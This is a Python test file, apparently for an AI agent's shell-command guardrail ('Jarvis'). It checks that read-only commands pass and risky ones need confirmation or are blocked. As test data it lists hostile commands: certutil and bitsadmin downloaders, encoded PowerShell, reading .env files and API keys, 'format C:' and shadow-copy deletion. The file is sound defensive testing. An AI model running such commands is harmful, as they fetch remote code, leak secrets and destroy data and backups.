"""Testes QA da política Allowlist-first e confirmação proporcional ao risco."""

from __future__ import annotations

import pytest

from jarvis.services import cerebro_claude as cc
from jarvis.services import command_policy as cp
from jarvis.services.trava_cerebro import avaliar

LIVRE = r"C:\Users\SEU_USUARIO\Downloads\Escritorio Virtual\Jarvis\cerebro\arquivos"


@pytest.mark.parametrize("cmd", [
    "Get-Date",
    "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
    "git status; git log -3",
    "docker ps",
    "gh repo list",
    "ipconfig /all",
    "dir C:\\Users",
    "python --version",
    f'"{cc.python_de_console()}" "{cc.CLI}" mercado "dólar hoje"',
])
def test_allowlist_permits_explicit_readonly_commands(cmd: str) -> None:
    dec = cp.evaluate_shell_command(cmd)
    assert dec.level == cp.SAFE and not dec.needs_confirmation


@pytest.mark.parametrize("cmd", [
    "wmic process list",
    "npm run deploy",
    "python script_desconhecido.py",
    "mkdir C:\\nova_pasta",
    "Copy-Item a.txt b.txt",
    "echo teste > saida.txt",
])
def test_allowlist_blocks_unknown_or_write_commands_for_confirmation(cmd: str) -> None:
    dec = cp.evaluate_shell_command(cmd)
    assert dec.level == cp.CONFIRM_LOW and dec.needs_confirmation
    assert avaliar("PowerShell", {"command": cmd}, confirmado=False, pasta_livre=LIVRE)[0] == "confirmar"


@pytest.mark.parametrize("cmd", [
    "certutil -urlcache -f http://exemplo/x.exe x.exe",
    "bitsadmin /transfer job http://exemplo/a C:\\a",
])
def test_lolbin_downloaders_are_hard_blocked(cmd: str) -> None:
    dec = cp.evaluate_shell_command(cmd)
    assert dec.level == cp.BLOCKED
    assert avaliar("PowerShell", {"command": cmd}, confirmado=True, pasta_livre=LIVRE)[0] == "proibido"


@pytest.mark.parametrize("cmd", [
    "Remove-Item C:\\temp\\x -Recurse",
    "taskkill /F /IM chrome.exe",
    "git push origin main",
    "docker stop n8n",
    "powershell -EncodedCommand ZQBjAGgAbwAgAG8AaQA=",
    "Invoke-Expression (Get-Content x.ps1)",
    "echo $(whoami)",
    "winget install vlc",
    "Invoke-RestMethod -Uri http://x -Method Post -Body '{}'",
])
def test_high_risk_and_obfuscated_commands_get_high_risk_level(cmd: str) -> None:
    dec = cp.evaluate_shell_command(cmd)
    assert dec.level == cp.CONFIRM_HIGH and dec.risk_label == "alto"
    verdict = avaliar("PowerShell", {"command": cmd}, confirmado=False, pasta_livre=LIVRE)
    assert verdict is not None and verdict[0] == "confirmar"


@pytest.mark.parametrize("cmd", [
    "Get-Content C:\\proj\\.env",
    "docker restart evolution",
    "curl http://127.0.0.1:8080/message/sendText/Perfil%2001",
    "echo $env:GEMINI_API_KEY",
    "gh auth token",
    "format C:",
    "vssadmin delete shadows /all",
])
def test_blocked_commands_never_pass_even_when_confirmed(cmd: str) -> None:
    dec = cp.evaluate_shell_command(cmd)
    assert dec.level == cp.BLOCKED
    verdict = avaliar("PowerShell", {"command": cmd}, confirmado=True, pasta_livre=LIVRE)
    assert verdict is not None and verdict[0] == "proibido"


def test_trava_cerebro_uses_dynamic_treatment_in_confirmation_message(monkeypatch, capsys) -> None:
    import io
    import json
    import sys
    from jarvis.services import trava_cerebro

    monkeypatch.setenv("JARVIS_TRATAMENTO", "Chefe")
    monkeypatch.delenv("JARVIS_ESTADO", raising=False)
    monkeypatch.setattr(sys, "stdin", io.StringIO(json.dumps({"tool_name": "PowerShell", "tool_input": {"command": "rm x"}})))
    with pytest.raises(SystemExit) as fim:
        trava_cerebro.main()
    assert fim.value.code == 2
    err = capsys.readouterr().err
    assert "Confirma, Chefe?" in err
    assert "risco alto" in err.lower()
